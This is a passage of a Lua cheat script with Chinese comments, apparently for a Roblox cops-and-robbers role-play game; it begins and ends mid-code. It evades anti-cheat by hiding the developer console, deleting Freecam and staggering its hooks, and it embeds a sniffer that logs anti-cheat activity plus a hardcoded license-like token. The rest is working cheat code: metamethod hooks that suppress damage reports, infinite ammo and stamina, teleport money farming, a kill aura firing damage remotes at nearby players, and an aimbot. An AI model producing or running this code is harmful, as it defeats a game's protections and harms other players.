-- 错开 0.2~1 秒再挂：不跟其它 hook 挤同一个 tick，进服自检那一下是干净的
task.spawn(function()
    task.wait(0.2 + math.random() * 0.8)
    pcall(_installHooks)
end)


pcall(function()
    _orig.task_spawn(function()
        while true do
            local ok, v = _orig.pcall(function() return StarterGui:GetCore("DevConsoleVisible") end)
            if ok and v then _orig.pcall(function() StarterGui:SetCore("DevConsoleVisible", false) end) end
            _orig.task_wait(2)
        end
    end)
end)
LP.ChildAdded:Connect(function(c)
    if c.Name == "Freecam" then _orig.task_delay(0.1, function() c:Destroy() end) end
end)

local AC_LICENSE = "cfut_GXGiuX3Hla4o7ozdiviP5oqIwrTvOEV2xCGYZjNP9c5dae15"
local function loadAcLicense()
    local ok, v = pcall(function()
        if isfile and not isfile("BCNK_ac.txt") then return nil end
        return readfile("BCNK_ac.txt")
    end)
    if not ok or type(v) ~= "string" then return nil end
    v = v:match("^%s*(.-)%s*$") or ""
    if v == "" then return nil end
    return v
end
AC_LICENSE = loadAcLicense() or AC_LICENSE
local ACStarted = false

local AC_SRC = [==[
-- ================= AC Passive Sniffer (5s flush) =================
local Players   = game:GetService("Players")
local LogSvc    = game:GetService("LogService")
local GuiSvc    = game:GetService("GuiService")
local RS        = game:GetService("ReplicatedStorage")
local HS        = game:GetService("HttpService")

local LP = Players.LocalPlayer

-- ================= 1. 目录与文件配置 =================
local ROOT    = "ACMonitor"
local SESSION = ROOT.."/SNIFF_"..os.date("%m%d_%H%M%S")
pcall(makefolder, ROOT)
pcall(makefolder, SESSION)

local FILE_LOG     = SESSION.."/Event.log"       -- 常规事件与日志
local FILE_SUSPECT = SESSION.."/SUSPECT.log"     -- 可疑行为记录
local FILE_KICK    = SESSION.."/KICK.log"        -- 踢出/断连记录
local FILE_TRACE   = SESSION.."/TRACE_ring.log"  -- 封禁前 5 秒内的最后行为快照

-- ================= 2. 缓冲区与定时落盘 =================
local Buffer = { [FILE_LOG]="", [FILE_SUSPECT]="", [FILE_KICK]="", [FILE_TRACE]="" }
local function append(f, text)
    Buffer[f] = Buffer[f] .. text .. "\n"
end

-- 每 5 秒强制写入一次文件
task.spawn(function()
    while true do
        task.wait(5)
        for path, content in pairs(Buffer) do
            if #content > 0 then
                local ok = pcall(appendfile, path, content)
                if ok then Buffer[path] = "" end
            end
        end
    end
end)

-- ================= 3. 行为环 (用于追溯封禁前) =================
local Ring, RMAX = {}, 30
local function pushRing(tag, msg)
    table.insert(Ring, 1, string.format("[%s][%s] %s", os.date("%H:%M:%S"), tag, tostring(msg)))
    if #Ring > RMAX then table.remove(Ring) end
end

local function dumpRingToTrace()
    local str = "=== Last 30 Actions Before Kick ===\n"
    for _, v in ipairs(Ring) do str = str .. v .. "\n" end
    -- 紧急立即写入，不经过 5 秒定时器
    pcall(writefile, FILE_TRACE, str)
end

-- ================= 4. 核心嗅探：LogService (带防刷屏) =================
local KW = {"kick","ban","anticheat","anti-cheat","cheat","detect",
            "exploit","disconnect","banned","punish","violation","tamper"}
local dropCount = 0
local lastDropTime = os.time()

LogSvc.MessageOut:Connect(function(msg, typ)
    local low = msg:lower()
    
    -- 过滤截图里那种疯狂刷屏的 Remote 丢弃日志
    if low:find("discarded event") or low:find("queue exhausted") then
        dropCount = dropCount + 1
        -- 每 10 秒记录一次累计刷屏次数
        if os.time() - lastDropTime >= 10 then
            append(FILE_LOG, string.format("[%s][THROTTLE] Remote spam detected. Approx %d dropped events in last 10s.", os.date("%H:%M:%S"), dropCount))
            dropCount = 0
            lastDropTime = os.time()
        end
        return
    end
    
    -- 记录普通日志
    append(FILE_LOG, string.format("[%s][%s] %s", os.date("%H:%M:%S"), typ.Name, msg))
    pushRing("LOG", msg)
    
    -- 关键词高亮
    for _, k in ipairs(KW) do
        if low:find(k, 1, true) then
            append(FILE_SUSPECT, string.format("[%s][MATCH:%s] %s", os.date("%H:%M:%S"), k, msg))
            break
        end
    end
end)

-- ================= 5. 核心嗅探：对象与属性变动 =================
-- 监听反作弊模块注入或高危对象生成
local SUS = {"anti","guard","shield","detect","ban","honeypot","trap"}
local function scan(inst)
    local n = inst.Name:lower()
    for _, k in ipairs(SUS) do
        if n:find(k,1,true) then
            local text = string.format("[%s] Object Added: %s (%s)", os.date("%H:%M:%S"), inst:GetFullName(), inst.ClassName)
            append(FILE_SUSPECT, text)
            pushRing("SUSPECT", text)
            break
        end
    end
end
for _, svc in ipairs({RS, workspace, Players, LP}) do
    pcall(function() svc.DescendantAdded:Connect(scan) end)
end

-- 监听本地玩家的属性变化（如武器状态、防封标记）
pcall(function()
    local function watch(inst)
        inst.AttributeChanged:Connect(function(attr)
            local val = tostring(inst:GetAttribute(attr))
            append(FILE_LOG, string.format("[%s][ATTR] %s.%s = %s", os.date("%H:%M:%S"), inst.Name, attr, val))
            pushRing("ATTR", inst.Name.."."..attr.."="..val)
        end)
    end
    watch(LP)
    for _, c in ipairs(LP:GetChildren()) do watch(c) end
end)

-- ================= 6. 封禁/断连瞬间捕获 (只读) =================
Players.PlayerRemoving:Connect(function(p)
    if p == LP then
        local reason = "unknown"
        pcall(function() reason = GuiSvc:GetErrorMessage() end)
        local msg = string.format("[%s] Kicked/Disconnected: %s", os.date("%H:%M:%S"), tostring(reason))
        pcall(appendfile, FILE_KICK, msg.."\n")
        dumpRingToTrace()
    end
end)

-- ================= 7. 初始化完成通知 =================
print("[AC Sniffer] 启动成功。纯被动嗅探，不会干扰游戏。")
print("[AC Sniffer] 每 5 秒自动保存一次数据。")
print("[AC Sniffer] 日志目录: " .. SESSION)]==]

local function ACStart()
    if ACStarted then return end
    ACStarted = true
    
    local okEnv, genv = _orig.pcall(function()
        return (getgenv and getgenv()) or getfenv(0) or _G
    end)
    if okEnv and type(genv) == "table" and AC_LICENSE then genv.AC_LICENSE = AC_LICENSE end
    local compile = loadstring or load
    local ok, chunk = _orig.pcall(compile, AC_SRC, "ACSniffer")
    if not ok or type(chunk) ~= "function" then return end
    _orig.pcall(chunk)
end

ACStart()
print("反作弊加载成功")

	return State
end

-- ===========================================================================
--  三、e 的功能实现 + 菜单声明（渲染进灵动岛面板）
-- ===========================================================================
local function RunFeatures(State, WindUI)
--[[
================================================================================
功能代码提取（逐项功能名注释版）
来源：五个圣奥脚本中可独立抽出的功能逻辑
说明：每段功能前以注释标注对应功能名；开关走各 Config / State 表。
      菜单 UI 框架、界面设置类控件未纳入；混淆主菜单（NF 完整版）中
      仅 reach 段为可读直接落地实现，其余 NF 独有功能的实现以介绍文档为准。
================================================================================
]]

-- ============================================================
-- 公共服务与辅助
-- ============================================================
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local Workspace = game:GetService("Workspace")
local LocalPlayer = Players.LocalPlayer

local function GetCharacter(player)
	player = player or LocalPlayer
	local character = player.Character
	if not character then return end
	local humanoid = character:FindFirstChildOfClass("Humanoid")
	local root = character:FindFirstChild("HumanoidRootPart") or character:FindFirstChild("Torso") or character:FindFirstChild("UpperTorso")
	if not humanoid or not root then return end
	return character, humanoid, root
end

local function IsAlive(player)
	local _, humanoid = GetCharacter(player)
	return humanoid ~= nil and humanoid.Health > 0
end

local function GetPlayerJob(player)
	return player and player.Team and player.Team.Name or "Civilian"
end

local CommonColors = {
	["红色"] = Color3.fromRGB(255, 0, 0),
	["黄色"] = Color3.fromRGB(255, 255, 0),
	["绿色"] = Color3.fromRGB(0, 255, 0),
	["蓝色"] = Color3.fromRGB(0, 150, 255),
	["紫色"] = Color3.fromRGB(150, 0, 255),
	["白色"] = Color3.fromRGB(255, 255, 255),
	["黑色"] = Color3.fromRGB(0, 0, 0),
	["青色"] = Color3.fromRGB(0, 255, 255),
	["橙色"] = Color3.fromRGB(255, 165, 0),
	["粉色"] = Color3.fromRGB(255, 105, 180),
}
local function GetRainbowColor(speed)
	speed = speed or 5
	return Color3.fromHSV((tick() % speed) / speed, 1, 1)
end
local function GetColor(name)
	if name == "彩虹色" then return GetRainbowColor() end
	return CommonColors[name] or Color3.fromRGB(255, 0, 0)
end

local RemoteFolder = ReplicatedStorage:WaitForChild("Remote", 30)
local PlayerEvent = RemoteFolder and RemoteFolder:WaitForChild("PlayerEvent", 30)
local PlayerFunc = RemoteFolder and RemoteFolder:WaitForChild("PlayerFunc", 30)

-- ============================================================
-- 全局状态表（各功能开关）
-- ============================================================
local _stateDefaults = {
	stamina = false,          -- 无限体力
	food = false,             -- 无限饥饿
	combatBlock = false,      -- 战斗拦截
	ghost = false,            -- 隐身
	noRagdoll = false,        -- 防布娃娃
	noFallDamage = false,     -- 防摔伤
	antiPrisonPull = false,   -- 防越狱拉回
	autoMoney = false,        -- 自动捡钱
	infiniteAmmo = false,     -- 无限子弹
	rapidFire = false,        -- 快速射击
	farmer = false,           -- 农民刷钱
	taxi = false,             -- 出租车刷钱
	bus = false,              -- 公交车刷钱
	autoMission = false,      -- 自动接取任务
	autoHack = false,         -- 自动黑客小游戏
	golf = false,             -- 高尔夫刷钱
	autoCuff = false,         -- 自动铐
}
for _k, _v in pairs(_stateDefaults) do State[_k] = _v end



-- ============================================================
-- 【无限体力】心跳把体力写满 100
-- ============================================================
-- 【无限饥饿】心跳把饥饿写满 100
-- 【无限子弹】武器 Config 弹药 / 备弹置无穷
local CoreModule
local InventoryModule
local CharacterModule
pcall(function()
	local framework = LocalPlayer:WaitForChild("PlayerScripts", 15):WaitForChild("Framework", 15)
	CharacterModule = require(framework:WaitForChild("Character", 15))
	CoreModule = require(framework:WaitForChild("Core", 15))
	local inv = framework.Character:FindFirstChild("Inventory")
	if inv then InventoryModule = require(inv) end
end)

RunService.Heartbeat:Connect(function()
	if CoreModule then
		if State.stamina then
			pcall(function() CoreModule.stamina = 100 end)
		end
		if State.food then
			pcall(function() CoreModule.food = 100 end)
		end
	end
	if State.infiniteAmmo then
		local characterFolder = Workspace:FindFirstChild("Characters") and Workspace.Characters:FindFirstChild(LocalPlayer.Name)
		if characterFolder then
			for _, gun in ipairs(characterFolder:GetChildren()) do
				local config = gun:FindFirstChild("Config")
				if config then
					local ammo = config:FindFirstChild("Ammo")
					local total = config:FindFirstChild("TotalAmmo")
					if ammo then ammo.Value = math.huge end
					if total then total.Value = math.huge end
				end
			end
		end
	end
end)

-- ============================================================
-- 【快速射击】getgc 改射击模式为全自动、RPM 拉满
-- ============================================================
local function ModifyWeaponStats()
	if not State.rapidFire or not getgc then return end
	for _, tbl in pairs(getgc(true)) do
		if type(tbl) == "table" then
			if rawget(tbl, "SHOOT_MODE") ~= nil then
				rawset(tbl, "SHOOT_MODE", 2)
			end
			if rawget(tbl, "RPM") ~= nil then
				rawset(tbl, "RPM", math.huge)
			end
		end
	end
end

-- ============================================================
-- 【战斗拦截】Hook namecall，丢弃 combatMode 的 FireServer
-- ============================================================
local oldCombatNamecall
local function setCombatBlock(enabled)
	State.combatBlock = enabled
	if enabled and not oldCombatNamecall and hookmetamethod and newcclosure then
		oldCombatNamecall = hookmetamethod(game, "__namecall", newcclosure(function(self, ...)
			local args = { ... }
			local method = getnamecallmethod()
			if State.combatBlock and method == "FireServer" and args[1] == "combatMode" then
				return nil
			end
			return oldCombatNamecall(self, ...)
		end))
	end
end

-- ============================================================
-- 【隐身】隐藏角色部件、上报隐藏位置，渲染循环保持透明
-- ============================================================
local ghostConnections = {}
local ghostRender
local function clearGhostConnections()
	for _, conn in ipairs(ghostConnections) do
		pcall(function() conn:Disconnect() end)
	end
	ghostConnections = {}
end

local function setGhostVisuals(character, enabled)
	if not character then return end
	pcall(function()
		character:SetAttribute("Invisible", enabled or nil)
		for _, obj in ipairs(character:GetDescendants()) do
			if obj:IsA("BasePart") and obj.Name ~= "HumanoidRootPart" then
				obj.LocalTransparencyModifier = enabled and 0.55 or 0
				obj.Material = enabled and Enum.Material.ForceField or Enum.Material.SmoothPlastic
			elseif obj:IsA("Decal") and obj.Name == "face" then
				obj.Transparency = enabled and 0.55 or 0
			end
		end
	end)
end

local function setGhostMode(enabled)
	State.ghost = enabled
	local character = LocalPlayer.Character
	if not character then return end
	if enabled then
		pcall(function()
			local stuff = ReplicatedStorage:FindFirstChild("Stuff")
			local locations = stuff and stuff:FindFirstChild("Locations")
			local target = locations and locations:GetChildren()[1] or nil
			if PlayerFunc then PlayerFunc:InvokeServer("hideCharacterLocation", target) end
		end)
		if InventoryModule and InventoryModule.canEquipSlot then
			pcall(function() InventoryModule.canEquipSlot(true) end)
		end
		if CharacterModule and CharacterModule.lockHumanoidState then
			pcall(function() CharacterModule.lockHumanoidState("ghostMode", nil) end)
		end
		setGhostVisuals(character, true)
		clearGhostConnections()
		if ghostRender then ghostRender:Disconnect() end
		ghostRender = RunService.RenderStepped:Connect(function()
			if State.ghost and LocalPlayer.Character then
				setGhostVisuals(LocalPlayer.Character, true)
			end
		end)
	else
		if ghostRender then ghostRender:Disconnect(); ghostRender = nil end
		clearGhostConnections()
		pcall(function() if PlayerFunc then PlayerFunc:InvokeServer("hideCharacterLocation", false) end end)
		setGhostVisuals(character, false)
	end
end

-- ============================================================
-- 【防布娃娃】Hook Ragdoll 激活入口，开启时不执行
-- ============================================================
local originalRagdollActivate
local originalRagdollActivateServer
pcall(function()
	local Ragdoll = require(ReplicatedStorage.Modules.Ragdoll)
	originalRagdollActivate = Ragdoll.activate
	originalRagdollActivateServer = Ragdoll.activateServer
	Ragdoll.activate = function(character, enable, duration, ...)
		if State.noRagdoll and enable then return end
		return originalRagdollActivate(character, enable, duration, ...)
	end
	if originalRagdollActivateServer then
		Ragdoll.activateServer = function(character, enable, duration, ...)
			if State.noRagdoll and enable then return end
			return originalRagdollActivateServer(character, enable, duration, ...)
		end
	end
end)

-- ============================================================
-- 【防摔伤】拦截 takeDamage 落地伤害上报
-- ============================================================
local oldDamageNamecall
pcall(function()
	local mt = getrawmetatable(game)
	oldDamageNamecall = mt.__namecall
	setreadonly(mt, false)
	mt.__namecall = newcclosure(function(self, ...)
		local args = { ... }
		local method = getnamecallmethod()
		if State.noFallDamage and method == "FireServer" and tostring(self) == "PlayerEvent" and args[1] == "takeDamage" then
			return nil
		end
		return oldDamageNamecall(self, ...)
	end)
	setreadonly(mt, true)
end)

-- ============================================================
-- 【防越狱拉回】覆写 charPivotTo 拉回与 "You can't leave prison yet" 通知
-- ============================================================
local originalCharPivotTo
local originalNotify
local function setAntiPrisonPull(enabled)
	State.antiPrisonPull = enabled
	pcall(function()
		local Algorithms = require(ReplicatedStorage.Modules.Algorithms)
		if enabled and not originalCharPivotTo then
			originalCharPivotTo = Algorithms.charPivotTo
			Algorithms.charPivotTo = function() return nil end
		elseif not enabled and originalCharPivotTo then
			Algorithms.charPivotTo = originalCharPivotTo
			originalCharPivotTo = nil
		end
	end)
	pcall(function()
		if not CoreModule then return end
		if enabled and not originalNotify then
			originalNotify = CoreModule.notify
			CoreModule.notify = function(config)
				if config and config.message and string.find(config.message, "You can't leave prison yet") then
					return nil
				end
				return originalNotify(config)
			end
		elseif not enabled and originalNotify then
			CoreModule.notify = originalNotify
			originalNotify = nil
		end
	end)
end

-- ============================================================
-- 通用辅助：取提示词位置 / 触发提示词 / 传送到坐标
-- ============================================================
local function getPromptPosition(prompt)
	if not prompt or not prompt.Parent then return end
	local parent = prompt.Parent
	if parent:IsA("BasePart") then return parent.Position end
	if parent:IsA("Attachment") then return parent.WorldPosition end
	if parent:IsA("Model") then
		local part = parent.PrimaryPart or parent:FindFirstChildWhichIsA("BasePart")
		if part then return part.Position end
	end
end

local function firePrompt(prompt)
	if not prompt then return end
	pcall(function()
		if fireproximityprompt then
			fireproximityprompt(prompt, 0)
		else
			prompt.HoldDuration = 0
			prompt:InputHoldBegin()
			task.wait(0.1)
			prompt:InputHoldEnd()
		end
	end)
end

local function teleportTo(pos)
	local character, _, root = GetCharacter(LocalPlayer)
	if not character or not root or not pos then return end
	local cf = CFrame.new(pos + Vector3.new(0, 3, 0))
	character:PivotTo(cf)
	pcall(function()
		if PlayerEvent then
			local id = ((character:GetAttribute("CharPivotToId") or 0) + 1) % 100
			character:SetAttribute("CharPivotToId", id)
			PlayerEvent:FireServer("charPivotTo", cf, character, id)
		end
	end)
end

-- ============================================================
-- 【自动捡钱】扫描就近 CashDrop / GetItem 提示词并抓取
-- ============================================================
local function startAutoMoneyLoop()
	task.spawn(function()
		while true do
			if State.autoMoney then
				local _, _, root = GetCharacter(LocalPlayer)
				if root then
					local bestPrompt, bestDist
					for _, obj in ipairs(Workspace:GetDescendants()) do
						if obj:IsA("ProximityPrompt") and (obj.Name == "CashDrop" or obj.Name == "GetItem") then
							local pos = getPromptPosition(obj)
							if pos then
								local dist = (root.Position - pos).Magnitude
								if not bestDist or dist < bestDist then
									bestDist = dist
									bestPrompt = obj
								end
							end
						end
					end
					if bestPrompt and bestDist and bestDist < 60 then
						if bestDist > 8 then
							teleportTo(getPromptPosition(bestPrompt))
							task.wait(0.3)
						end
						firePrompt(bestPrompt)
					end
				end
			end
			task.wait(0.3)
		end
	end)
end
startAutoMoneyLoop()

-- ============================================================
-- 刷钱配置
-- ============================================================
local MoneyConfig = {
	missionInterval = 2,        -- 接取间隔控制（秒）
	priorityHighReward = false, -- 优先高收益任务
	taxiSafe = false,           -- 安全模式(出租车)
	taxiDelayMode = "随机时间", -- 出租车延迟模式：随机时间 / 距离测算
	taxiOrigin = nil,
}

local function getTeamJobs()
	if not getgc then return end
	for _, v in pairs(getgc(true)) do
		if type(v) == "table" and rawget(v, "teamJobs") then
			return v.teamJobs
		end
	end
end

local function hasActiveMission()
	if LocalPlayer:GetAttribute("Mission") then return true end
	local jobs = getTeamJobs()
	if jobs then
		for _, job in pairs(jobs) do
			if job.joined then return true end
		end
	end
	return false
end

local function getBestMission()
	local jobs = getTeamJobs()
	if not jobs then return end
	local bestId, bestScore = nil, -math.huge
	for id, job in pairs(jobs) do
		if not job.joined then
			if not MoneyConfig.priorityHighReward then return id end
			local score = (job.profitability or 1) * 1000000 + (job.reward or 0)
			if score > bestScore then
				bestScore = score
				bestId = id
			end
		end
	end
	return bestId
end

-- ============================================================
-- 【自动接取任务】【优先高收益任务】【接取间隔控制】循环挑任务入队
-- ============================================================
local function startMissionLoop()
	task.spawn(function()
		while true do
			if State.autoMission and PlayerFunc and not hasActiveMission() then
				local id = getBestMission()
				if id then
					pcall(function()
						PlayerFunc:InvokeServer("talkToMission", tostring(id) .. "join")
					end)
				end
			end
			task.wait(MoneyConfig.missionInterval)
		end
	end)
end
startMissionLoop()

-- ============================================================
-- 【农民刷钱】找 Farmer 交付点传送 + 就近 Pick Up 抓取
-- ============================================================
local function getFarmerDropOff()
	local gameplay = ReplicatedStorage:FindFirstChild("Gameplay")
	local missions = gameplay and gameplay:FindFirstChild("Missions")
	local active = missions and missions:FindFirstChild("Active")
	if active then
		for _, mission in ipairs(active:GetChildren()) do
			if mission.Name:find("^Farmer") then
				for _, name in ipairs({ "DropOff", "Target", "Goal" }) do
					local obj = mission:FindFirstChild(name)
					if obj and obj:IsA("BasePart") then return obj.Position end
					if obj and obj:IsA("ObjectValue") and obj.Value and obj.Value:IsA("BasePart") then
						return obj.Value.Position
					end
				end
			end
		end
	end
end

local function startFarmerLoop()
	task.spawn(function()
		while true do
			if State.farmer then
				local drop = getFarmerDropOff()
				if drop then
					teleportTo(drop)
					task.wait(0.4)
				end
				local _, _, root = GetCharacter(LocalPlayer)
				if root then
					local best, bestDist
					for _, obj in ipairs(Workspace:GetDescendants()) do
						if obj:IsA("ProximityPrompt") and obj.ActionText == "Pick Up" then
							local pos = getPromptPosition(obj)
							if pos then
								local dist = (root.Position - pos).Magnitude
								if not bestDist or dist < bestDist then
									bestDist, best = dist, obj
								end
							end
						end
					end
					if best then firePrompt(best) end
				end
			end
			task.wait(0.3)
		end
	end)
end
startFarmerLoop()

-- ============================================================
-- 【出租车刷钱】【安全模式】【延迟模式】跟随客户位置，可回原点等待
-- ============================================================
local function startTaxiLoop()
	task.spawn(function()
		local lastTargetPos
		while true do
			if State.taxi then
				local clientContent = Workspace:FindFirstChild("Gameplay")
				clientContent = clientContent and clientContent:FindFirstChild("Entities")
				clientContent = clientContent and clientContent:FindFirstChild("ClientContent")
				if clientContent and clientContent:IsA("Model") then
					local targetPart = clientContent.PrimaryPart or clientContent:FindFirstChildWhichIsA("BasePart")
					local _, _, root = GetCharacter(LocalPlayer)
					if targetPart and root then
						local currentPos = targetPart.Position
						local changed = lastTargetPos == nil or (currentPos - lastTargetPos).Magnitude > 5
						if changed then
							lastTargetPos = currentPos
							if MoneyConfig.taxiSafe and MoneyConfig.taxiOrigin then
								root.CFrame = CFrame.new(MoneyConfig.taxiOrigin)
								local distance = (MoneyConfig.taxiOrigin - currentPos).Magnitude
								local waitTime
								if MoneyConfig.taxiDelayMode == "距离测算" then
									local d = math.clamp(distance, 2000, 6000)
									waitTime = math.clamp(15 + (d - 2000) / 4000 * 30 + (math.random() * 2 - 1), 15, 45)
								else
									waitTime = distance > 2000 and math.random(15, 45) or 15
								end
								task.wait(waitTime)
							end
							root.CFrame = CFrame.new(currentPos)
						end
					end
				end
			end
			task.wait(0.5)
		end
	end)
end
startTaxiLoop()

-- ============================================================
-- 【公交车刷钱】定位公交 Area，席位校正到区域坐标
-- ============================================================
local function getBusArea()
	local gameplay = Workspace:FindFirstChild("Gameplay")
	local entities = gameplay and gameplay:FindFirstChild("Entities")
	local clientContent = entities and entities:FindFirstChild("ClientContent")
	local child = clientContent and clientContent:GetChildren()[1]
	return child and child:FindFirstChild("Area")
end

local function startBusLoop()
	task.spawn(function()
		while true do
			if State.bus then
				local area = getBusArea()
				local _, hum, root = GetCharacter(LocalPlayer)
				if area and hum and root then
					local seat = hum.SeatPart
					if seat then
						local newCF = ((area.CFrame * CFrame.new(17.5, 3, 6.5)) * CFrame.Angles(0, math.rad(270), 0)) * root.CFrame:ToObjectSpace(seat.CFrame)
						seat.CFrame = newCF
						seat.AssemblyLinearVelocity = Vector3.zero
						seat.AssemblyAngularVelocity = Vector3.zero
						task.wait(0.1)
						hum.Sit = false
					else
						root.CFrame = (area.CFrame * CFrame.new(17.5, 3, 6.5)) * CFrame.Angles(0, math.rad(270), 0)
					end
					task.wait(5)
				end
			end
			task.wait(1)
		end
	end)
end
startBusLoop()

-- ============================================================
-- 【自动黑客小游戏】禁用小游戏规则，覆写 hackingMinigame / startMinigame 直接成功
-- ============================================================
local autoHackOriginal = {}
local function setAutoHack(enabled)
	State.autoHack = enabled
	pcall(function()
		local framework = LocalPlayer.PlayerScripts:FindFirstChild("Framework")
		local char = framework and require(framework:FindFirstChild("Character"))
		local rules = require(ReplicatedStorage.Modules.GameRules)
		if rules then
			rules.disableHacking = enabled
			rules.disableMinigames = enabled
		end
		if char then
			if not autoHackOriginal.hackingMinigame then
				autoHackOriginal.hackingMinigame = char.hackingMinigame
			end
			if not autoHackOriginal.startMinigame then
				autoHackOriginal.startMinigame = char.startMinigame
			end
			if enabled then
				char.hackingMinigame = function() return true end
				char.startMinigame = function() return true end
			else
				if autoHackOriginal.hackingMinigame then
					char.hackingMinigame = autoHackOriginal.hackingMinigame
				end
				if autoHackOriginal.startMinigame then
					char.startMinigame = autoHackOriginal.startMinigame
				end
			end
		end
	end)
end

-- ============================================================
-- 【高尔夫刷钱】开房下注 ready，挥杆后把球传送到旗杆
-- ============================================================
local function startGolfLoop()
	task.spawn(function()
		local function findPath(parts)
			local obj = Workspace
			for _, name in ipairs(parts) do
				obj = obj and obj:FindFirstChild(name)
				if not obj then return end
			end
			return obj
		end
		while true do
			if State.golf and PlayerFunc then
				pcall(function()
					PlayerFunc:InvokeServer("miniGolf", "createLobby")
					task.wait(0.1)
					PlayerFunc:InvokeServer("miniGolf", "setLobbyBid", { bid = 500 })
					task.wait(0.1)
					PlayerFunc:InvokeServer("miniGolf", "setLobbyReady")
					task.wait(4)
					PlayerFunc:InvokeServer("miniGolf", "shot")
					task.wait(0.5)
					local ball = findPath({ "Gameplay", "Entities", "Content", LocalPlayer.Name })
					local target = findPath({ "Gameplay", "Entities", "Content", "_Flag", "FlagPole", "Part" })
					if ball and target and ball:IsA("BasePart") then
						ball.Position = target.Position
					end
				end)
			end
			task.wait(State.golf and 5 or 1)
		end
	end)
end
startGolfLoop()

-- ============================================================
-- 战斗目标筛选辅助：只警 / 只民 / 战斗检测
-- ============================================================
local CombatConfig = {
	auraEnabled = false,
	auraRange = 50,
	auraDamage = 5,
	auraInterval = 0.05,
	auraOnlyPolice = false,
	auraOnlyCivilian = false,
	auraCombatCheck = false,
}

local function targetAllowed(player, onlyPolice, onlyCivilian)
	if not player or player == LocalPlayer then return false end
	if onlyPolice then return player.Team and player.Team.Name == "Police" end
	if onlyCivilian then return player.Team and player.Team.Name == "Civilian" end
	return true
end

local function inCombat(player, enabled)
	if not enabled then return true end
	return player:GetAttribute("CombatMode") == true or player:GetAttribute("Pursuit") == true
end

-- ============================================================
-- 【杀戮光环】就近目标 FireServer damage，范围 / 伤害倍率 / 间隔 / 只警只民 / 战斗检测
-- ============================================================
local auraLast = 0
RunService.Heartbeat:Connect(function()
	if not CombatConfig.auraEnabled or not PlayerEvent then return end
	local now = tick()
	if now - auraLast < CombatConfig.auraInterval then return end
	local _, _, myRoot = GetCharacter(LocalPlayer)
	if not myRoot then return end
	local nearest, nearestDist
	for _, player in ipairs(Players:GetPlayers()) do
		if targetAllowed(player, CombatConfig.auraOnlyPolice, CombatConfig.auraOnlyCivilian) and IsAlive(player) and inCombat(player, CombatConfig.auraCombatCheck) then
			local _, _, root = GetCharacter(player)
			if root then
				local dist = (root.Position - myRoot.Position).Magnitude
				if dist <= CombatConfig.auraRange and (not nearestDist or dist < nearestDist) then
					nearestDist = dist
					nearest = player
				end
			end
		end
	end
	if nearest then
		local _, _, root = GetCharacter(nearest)
		local myPos = myRoot.Position
		pcall(function()
			PlayerEvent:FireServer("damage", {
				bodyParts = { { "Head", 1 } },
				shotCode = { myPos, (root.Position - myPos).Unit },
				pos = root.Position,
				target = nearest,
				damageFactor = CombatConfig.auraDamage,
				bulletProofTool = false,
			})
		end)
		auraLast = now
	end
end)

-- ============================================================
-- 【自瞄】Fov 圈 / 准心 / 追踪线 / 队伍 / 好友 / 墙壁 / 预判 / 只警只民 / 战斗检测 / 锁定模式 / 部位 / 平滑度 / 颜色
-- ============================================================
local AimConfig = {
	enabled = false,
	prediction = false,
	teamCheck = false,
	wallCheck = false,
	showFov = false,
	showCrosshair = false,
	showTracer = false,
	friendCheck = false,
	onlyPolice = false,
	onlyCivilian = false,
	combatCheck = false,
	fov = 50,
	smoothness = 1,
	targetMode = "准心最近",
	targetPart = "头",
	color = "红色",
	fovThickness = 2,
}

local AimFOV = Drawing.new("Circle")
AimFOV.Filled = false
AimFOV.NumSides = 64
local AimTracer = Drawing.new("Line")
local AimCrosshair = {
	Top = Drawing.new("Line"),
	Bottom = Drawing.new("Line"),
	Left = Drawing.new("Line"),
	Right = Drawing.new("Line"),
	Center = Drawing.new("Line"),
}
for _, line in pairs(AimCrosshair) do
	line.Thickness = 2
	line.Visible = false
end

local PartMap = {
	["头"] = { "Head" },
	["胸"] = { "UpperTorso", "Torso" },
	["左手"] = { "LeftHand", "Left Arm" },
	["右手"] = { "RightHand", "Right Arm" },
	["左腿"] = { "LeftFoot", "Left Leg" },
	["右腿"] = { "RightFoot", "Right Leg" },
}

local function aimTargetPart(char)
	for _, name in ipairs(PartMap[AimConfig.targetPart] or { "Head" }) do
		local part = char:FindFirstChild(name)
		if part then return part end
	end
	return char:FindFirstChild("HumanoidRootPart")
end

local function aimVisible(part)
	if not AimConfig.wallCheck then return true end
	local camera = Workspace.CurrentCamera
	local params = RaycastParams.new()
	params.FilterDescendantsInstances = { LocalPlayer.Character, camera }
	params.FilterType = Enum.RaycastFilterType.Exclude
	params.IgnoreWater = true
	local hit = Workspace:Raycast(camera.CFrame.Position, part.Position - camera.CFrame.Position, params)
	return not hit or hit.Instance:IsDescendantOf(part.Parent)
end

local function getBestAimTarget()
	local camera = Workspace.CurrentCamera
	if not camera then return end
	local center = Vector2.new(camera.ViewportSize.X / 2, camera.ViewportSize.Y / 2)
	local best, bestValue
	for _, player in ipairs(Players:GetPlayers()) do
		if player ~= LocalPlayer and IsAlive(player) and targetAllowed(player, AimConfig.onlyPolice, AimConfig.onlyCivilian) and inCombat(player, AimConfig.combatCheck) then
			local teamSkip = AimConfig.teamCheck and LocalPlayer.Team and player.Team == LocalPlayer.Team
			local friendSkip = false
			if AimConfig.friendCheck then
				local ok, friend = pcall(function() return LocalPlayer:IsFriendsWith(player.UserId) end)
				friendSkip = ok and friend
			end
			if not teamSkip and not friendSkip then
				local char = player.Character
				local part = char and aimTargetPart(char)
				local _, hum, root = GetCharacter(player)
				if part and hum and root and aimVisible(part) then
					local screen, onScreen = camera:WorldToViewportPoint(part.Position)
					if onScreen then
						local fov = (Vector2.new(screen.X, screen.Y) - center).Magnitude
						if fov <= AimConfig.fov then
							local score
							if AimConfig.targetMode == "距离最近" then
								local _, _, myRoot = GetCharacter(LocalPlayer)
								score = myRoot and (myRoot.Position - root.Position).Magnitude or math.huge
							elseif AimConfig.targetMode == "血量最低" then
								score = hum.Health
							else
								score = fov
							end
							if not bestValue or score < bestValue then
								bestValue = score
								best = { player = player, part = part, screen = screen }
							end
						end
					end
				end
			end
		end
	end
	return best
end

RunService.RenderStepped:Connect(function(dt)
	local camera = Workspace.CurrentCamera
	if not camera then return end
	local center = Vector2.new(camera.ViewportSize.X / 2, camera.ViewportSize.Y / 2)
	local color = GetColor(AimConfig.color)
	AimFOV.Position = center
	AimFOV.Radius = AimConfig.fov
	AimFOV.Thickness = AimConfig.fovThickness
	AimFOV.Color = color
